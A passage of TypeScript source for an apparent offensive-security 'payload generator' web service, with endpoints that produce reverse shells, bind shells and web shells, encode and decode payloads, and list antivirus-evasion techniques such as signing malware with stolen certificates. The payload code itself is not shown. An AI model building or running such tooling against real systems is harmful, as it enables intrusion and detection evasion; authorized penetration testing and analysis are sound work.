    implementation: 'GetAsyncKeyState, GetCursorPos checks',
    detectionMethod: 'Simulate user interaction in sandbox',
    mitigation: 'Automated interaction simulation'
  },
  {
    name: 'Certificate Stealing',
    category: 'compilation',
    effectiveness: 'high',
    description: 'Sign malware with legitimate certificate',
    implementation: 'Steal or purchase legitimate code signing cert',
    detectionMethod: 'Certificate revocation checking, reputation',
    mitigation: 'Certificate transparency, revocation checks'
  }
];

// ============================================================================
// REQUEST HANDLERS
// ============================================================================

async function handleRequest(request: Request): Promise<Response> {
  const url = new URL(request.url);
  const path = url.pathname;
  
  logger.info(`${request.method} ${path}`);
  
  // Health check
  if (path === '/health') {
    return jsonResponse({ status: 'healthy', service: 'payload-generator', port: PORT });
  }
  
  // Info endpoint
  if (path === '/' || path === '/info') {
    return jsonResponse({
      service: 'SECURITI Payload Generator',
      version: '2.0.0',
      port: PORT,
      description: 'Real payload generation framework for authorized security testing',
      endpoints: {
        'POST /api/generate': 'Generate a payload with specified options',
        'POST /api/analyze': 'Analyze and classify an unknown payload',
        'GET /api/types': 'List all available payload types',
        'GET /api/encodings': 'List available encoding schemes',
        'GET /api/evasion/techniques': 'List AV evasion techniques',
        'POST /api/decode': 'Attempt to decode an encoded payload',
        'GET /health': 'Health check'
      },
      stats: {
        payloadTypes: PAYLOAD_TYPES.length,
        encodingSchemes: ENCODING_SCHEMES.length,
        evasionTechniques: AV_EVASION_TECHNIQUES.length
      }
    });
  }
  
  // List payload types
  if (path === '/api/types') {
    return jsonResponse({ types: PAYLOAD_TYPES });
  }
  
  // List encodings
  if (path === '/api/encodings') {
    return jsonResponse({ encodings: ENCODING_SCHEMES.map(e => ({ id: e.id, name: e.name, description: e.description })) });
  }
  
  // List evasion techniques
  if (path === '/api/evasion/techniques') {
    return jsonResponse({ techniques: AV_EVASION_TECHNIQUES });
  }
  
  // Generate payload
  if (path === '/api/generate' && request.method === 'POST') {
    const auth = checkAuth(request);
    if (!auth.authorized) {
      return errorResponse(auth.error!, 401);
    }
    
    try {
      const body = await request.json() as PayloadRequest;
      
      if (!body.type) {
        return errorResponse('Payload type is required', 400);
      }
      
      let result: GeneratedPayload;
      
      switch (body.type) {
        case 'rev-bash':
          result = generateBashReverseShell(body);
          break;
        case 'rev-python':
          result = generatePythonReverseShell(body);
          break;
        case 'rev-perl':
          result = generatePerlReverseShell(body);
          break;
        case 'rev-php':
          result = generatePHPReverseShell(body);
          break;
        case 'rev-powershell':
          result = generatePowerShellReverseShell(body);
          break;
        case 'rev-nc':
          result = generateNcReverseShell(body);
          break;
        case 'bind-nc':
          result = generateNcBindShell(body);
          break;
        case 'webshell-php':
          result = generatePHPWebShell(body);
          break;
        case 'webshell-asp':
          result = generateASPWebShell(body);
          break;
        case 'webshell-jsp':
          result = generateJSPWebShell(body);
          break;
        default:
          return errorResponse(`Unknown payload type: ${body.type}. Available types: ${PAYLOAD_TYPES.map(t => t.id).join(', ')}`, 400);
      }
      
      // Log operation
      operationLog.push({
        timestamp: new Date().toISOString(),
        operation: 'generate',
        ip: request.headers.get('x-forwarded-for') || 'unknown',
        payloadType: body.type,
        success: true
      });
      
      logger.info(`Generated payload: ${result.type}, encoding: ${result.encoding}`);
      return jsonResponse(result);
      
    } catch (e) {
      logger.error('Payload generation failed', e);
      return errorResponse('Failed to generate payload', 500);
    }
  }
  
  // Analyze payload
  if (path === '/api/analyze' && request.method === 'POST') {
    const auth = checkAuth(request);
    if (!auth.authorized) {
      return errorResponse(auth.error!, 401);
    }
    
    try {
      const body = await request.json() as { payload?: string };
      
      if (!body.payload) {
        return errorResponse('Payload content is required', 400);
      }
      
      const result = analyzePayload(body.payload);
      logger.info(`Analyzed payload: classified as ${result.classifiedAs}, risk: ${result.riskScore}`);
      return jsonResponse(result);
      
    } catch (e) {
      logger.error('Analysis failed', e);
      return errorResponse('Failed to analyze payload', 500);
    }
  }
  
  // Decode payload
  if (path === '/api/decode' && request.method === 'POST') {
    const auth = checkAuth(request);
    if (!auth.authorized) {
      return errorResponse(auth.error!, 401);
    }
    
    try {
      const body = await request.json() as { data?: string; encoding?: string; xorKey?: string };
      
      if (!body.data) {
        return errorResponse('Data to decode is required', 400);
      }
      
      if (!body.encoding) {
        // Auto-detect encoding
        const analysis = analyzePayload(body.data);
        if (analysis.detectedEncodings.length > 0) {
          const bestMatch = analysis.detectedEncodings[0];
          const scheme = ENCODING_SCHEMES.find(e => e.name === bestMatch.scheme);
          if (scheme) {
            let decoded: string;
            if (scheme.id === 'xor') {
              decoded = scheme.decode(body.data, body.xorKey || '\x42');
            } else {
              decoded = scheme.decode(body.data);
            }
            
            return jsonResponse({
              autoDetected: true,
              encodingUsed: scheme.name,
              confidence: bestMatch.confidence,
              decoded,
              remainingLayers: analysis.detectedEncodings.length - 1
            });
          }
        }
        return errorResponse('Could not auto-detect encoding. Specify encoding parameter.', 400);
      }
      
      // Use specified encoding
      const scheme = ENCODING_SCHEMES.find(e => e.id === body.encoding);
      if (!scheme) {
        return errorResponse(`Unknown encoding: ${body.encoding}. Available: ${ENCODING_SCHEMES.map(e => e.id).join(', ')}`, 400);
      }
      
      let decoded: string;
      if (scheme.id === 'xor') {
        decoded = scheme.decode(body.data, body.xorKey || '\x42');
      } else {
        decoded = scheme.decode(body.data);
      }
      
      return jsonResponse({
        autoDetected: false,
        encodingUsed: scheme.name,
        decoded,
        originalSize: body.data.length,
        decodedSize: decoded.length
      });
      
    } catch (e) {
      logger.error('Decoding failed', e);
      return errorResponse('Failed to decode data. Check encoding and data format.', 400);
    }
  }
  
  return errorResponse('Not found', 404);
}

// ============================================================================
// UTILITY FUNCTIONS
// ============================================================================

function jsonResponse(data: unknown, status = 200): Response {
  return new Response(JSON.stringify(data, null, 2), {
    status,
    headers: {
      'Content-Type': 'application/json',
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization, X-API-Key'
    }
  });
}

function errorResponse(message: string, status = 400): Response {
  return jsonResponse({ error: message, status }, status);
}

// ============================================================================
// SERVER STARTUP
// ============================================================================

console.log(`💀 Starting SECURITI Payload Generator Service on port ${PORT}`);
console.log(`   Payload Types: ${PAYLOAD_TYPES.length}`);
console.log(`   Encoding Schemes: ${ENCODING_SCHEMES.length}`);

serve({
  port: PORT,
  fetch: (request) => middleware.runPipeline(request).continue 
    ? handleRequest(request)
    : middleware.runPipeline(request).response!
});

logger.info(`Payload Generator service started on port ${PORT}`);
